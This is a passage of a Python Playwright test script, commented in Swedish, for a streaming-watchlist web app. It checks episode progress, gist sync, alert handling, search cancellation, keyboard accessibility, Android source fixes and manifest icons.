    pg.click("#epBody [data-ee='1']"); pg.wait_for_timeout(100); pg.click("#epBody [data-ee='2']"); pg.wait_for_timeout(100)
    ep2 = pg.evaluate("[eps['tv/990'].n, $('openEpsLink').textContent]")
    check(ep1 == [2, 3] and ep2 == [[1, 3], "📋 Avsnitt · fortsätt med S1 E3"], f"avsnitt: bocka av ger nästa avsnitt i detaljvyn ({ep1}, {ep2})")
    pg.click("#epAll"); pg.wait_for_timeout(200)
    ep3 = pg.evaluate("[eps['tv/990'].n, eps['tv/990'].s['1']]")
    pg.click("#epBody [data-es='2']"); pg.wait_for_selector("#epBody .epnone", timeout=3000)
    ep4 = [pg.locator("#epBody [data-ee]").count(), pg.locator("#epBody .epnone").inner_text()]
    check(ep3 == [[2, 1], [1, 2, 3]] and ep4 == [1, "Inte ute"], f"avsnitt: hela säsongen och avsnitt som inte kommit ut ({ep3}, {ep4})")
    # Veckokontroll 7/12: aviserade men inte sända avsnitt räknas inte som "nästa", och fokus stannar på ✓.
    pg.click("#epBody [data-ee='1']"); pg.wait_for_timeout(150)
    ep5 = pg.evaluate("[eps['tv/990'].n, document.activeElement?.dataset?.ee || null, $('openEpsLink').textContent]")
    check(ep5 == [None, "1", "📋 Avsnitt"], f"avsnitt: inget 'nästa' för avsnitt som inte sänts, fokus kvar på ✓ ({ep5})")
    ec = pg.evaluate("""() => { const ss = [{ n:1, c:3 }, { n:2, c:4 }], s = { '1':[1, 2, 3] };
        return [epCompute(s, ss, [2, 2]), epCompute({ '2':[2] }, ss, [2, 2]), epCompute(s, ss, null), epCompute(s, ss, undefined), epCompute({ '1':[2] }, ss, [1, 2])]; }""")
    check(ec == [[2, 1], None, None, [2, 1], None], f"avsnitt: nästa avsnitt begränsas till det senast sända ({ec})")
    pg.evaluate("closeSheets()")
    # Nästa avsnitt räknas om när avsnittslistan öppnas (t.ex. efter ett nytt avsnitt), utan att tidsstämpeln ändras.
    rc = pg.evaluate("""async () => { eps['tv/990'] = { t:5, s:{ '1':[1, 2, 3], '2':[1] }, n:[2, 2] };
        openDetail('tmdb:tv/990', { show:{ showType:'series', tmdbId:'tv/990', title:'Avsnittsserie', imageSet:{} }, added:{ netflix:0 }, links:{}, approx:{}, search:true });
        openEpisodes(tvItems['tv/990'] || { show:{ tmdbId:'tv/990', title:'Avsnittsserie' } });
        await new Promise(r => setTimeout(r, 600));
        return [eps['tv/990'].n, eps['tv/990'].t, $('openEpsLink').textContent]; }""")
    check(rc == [None, 5, "📋 Avsnitt"], f"avsnitt: nästa avsnitt räknas om när listan öppnas ({rc})")
    pg.evaluate("closeSheets()")
    syn = pg.evaluate("""async () => { await syncNow();
        return cleanEps({ 'tv/1':{ t:1, s:{ '1':[1, 'x', -2, 1], 'a':[1] }, n:['a', 1] }, 'movie/2':{ t:1, s:{} }, 'tv/3':'<b>' }); }""")
    check('"tv/990"' in (gist["content"] or "") and syn == {"tv/1": {"t": 1, "s": {"1": [1]}, "n": None}},
          f"avsnitt: synkas via gisten och okända värden ignoreras ({syn})")
    # Bevakningen: ett borttaget larm kommer inte tillbaka även när många nya larm kommit efter det.
    al = pg.evaluate("""() => { const saved = alerts; alerts = [];
        addAlert({ id:'exp|movie/1|netflix', text:'Försvinner' }); alerts[0].done = true;
        for (let i = 0; i < 60; i++) addAlert({ id:'t' + i, text:'Nytt ' + i, item:{ show:{ title:'x' } } });
        const r = [addAlert({ id:'exp|movie/1|netflix', text:'Försvinner' }), alerts.filter(a => !a.done).length,
                   alerts.filter(a => a.done).every(a => !a.item)];
        alerts = saved; return r; }""")
    check(al == [False, 40, True], f"bevakning: borttagna larm kommer inte tillbaka ({al})")
    # Sökning: en sökning som ersatts av en ny slutar slå upp tjänster (sparar TMDB-anrop).
    fs = pg.evaluate("""async () => { const items = [...Array(30)].map((_, i) => searchItem({ id:880000 + i, title:'x' }, 'movie'));
        let n = 0; await fillServices(items, () => n++ < 1); return items.filter(it => !it.pending).length; }""")
    check(fs == 12, f"sök: tjänsteuppslag avbryts när sökningen ersatts ({fs} av 30 uppslagna)")
    # Tillgänglighet: länkar som fungerar som knappar har role="button" (även nya), och mellanslag trycker på dem.
    pg.evaluate("""() => { closeSheets(); const a = document.createElement('a'); a.href = '#'; a.id = 'kbTest'; a.textContent = 'Test';
        window.__kb = 0; a.onclick = e => { e.preventDefault(); window.__kb++; }; document.body.appendChild(a);
        alerts.unshift({ id:'kb', text:'Tangentbord', t:Date.now() }); renderAlerts(); }""")
    pg.wait_for_timeout(50); pg.focus("#kbTest"); pg.keyboard.press("Space")
    kb = pg.evaluate("""() => [$('closeSettings').getAttribute('role'), $('kbTest').getAttribute('role'), window.__kb,
        document.querySelectorAll('#alerts .atxt[role="button"][tabindex="0"]').length > 0]""")
    pg.evaluate("() => { $('kbTest').remove(); alerts = alerts.filter(a => a.id !== 'kb'); renderAlerts(); }")
    check(kb == ["button", "button", 1, True], f"tillgänglighet: länkknappar och larm fungerar med tangentbord ({kb})")
    b.close()

# Android: tydligt avgränsade rättningar som inte kan köras här kontrolleras i källkoden (bygget görs av GitHub Actions).
KT = ROOT / "android/app/src/main/java/se/persgatan/nyttattse"
main_kt, tv_kt = (KT / "MainActivity.kt").read_text(), (KT / "TvRemote.kt").read_text()
check("LOAD_CACHE_ONLY" not in main_kt and "LOAD_CACHE_ELSE_NETWORK" in main_kt and "fallback = 0" in main_kt.split("onPageFinished", 1)[1].split("doUpdateVisitedHistory", 1)[0],
      "Android: cachereserven stoppar inte nätanrop och nollställs när sidan laddats")
check(re.search(r"shareWorker\.execute \{\s*val title = ytTitle", main_kt) is not None, "Android: YouTube-uppslaget har en egen tråd")
check("restarts.size >= 2" in main_kt.split("onRenderProcessGone", 1)[1], "Android: högst två omstarter av renderaren per minut")
check('getString("pin", null)' in tv_kt and 'putString("pin|$host"' not in tv_kt, "Android: TV:ns nyckel knyts inte till IP-adressen")

# Veckokontroll 7/12: säsongslistor rensas som andra cacheposter, och översikten litar bara på uppslag som finns kvar.
SRC = (ROOT / "index.html").read_text()
check('"seasons|", "epl|", "sa404|"]' in SRC and "c.t < 2*864e5 ? c.names" in SRC, "cache: säsongslistor och avsnittslänkar rensas och Allt på … använder högst två dygn gamla uppslag")

# Hemskärmsikoner: PNG i 192 och 512 px, en maskable och en apple-touch-icon.
man = json.loads((ROOT / "manifest.json").read_text())
icons = {(i["src"], i.get("purpose", "any")) for i in man["icons"]}
check({("icon-192.png", "any"), ("icon-512.png", "any"), ("icon-maskable-512.png", "maskable")} <= icons
      and all((ROOT / f).exists() for f in ("icon-192.png", "icon-512.png", "icon-maskable-512.png", "icon-180.png"))
      and 'rel="apple-touch-icon" href="icon-180.png"' in (ROOT / "index.html").read_text(), "manifest: PNG-ikoner och apple-touch-icon finns")

print("JS-fel:" , [e for e in errs if e.startswith("JS")])
sys.exit(1 if errs else 0)
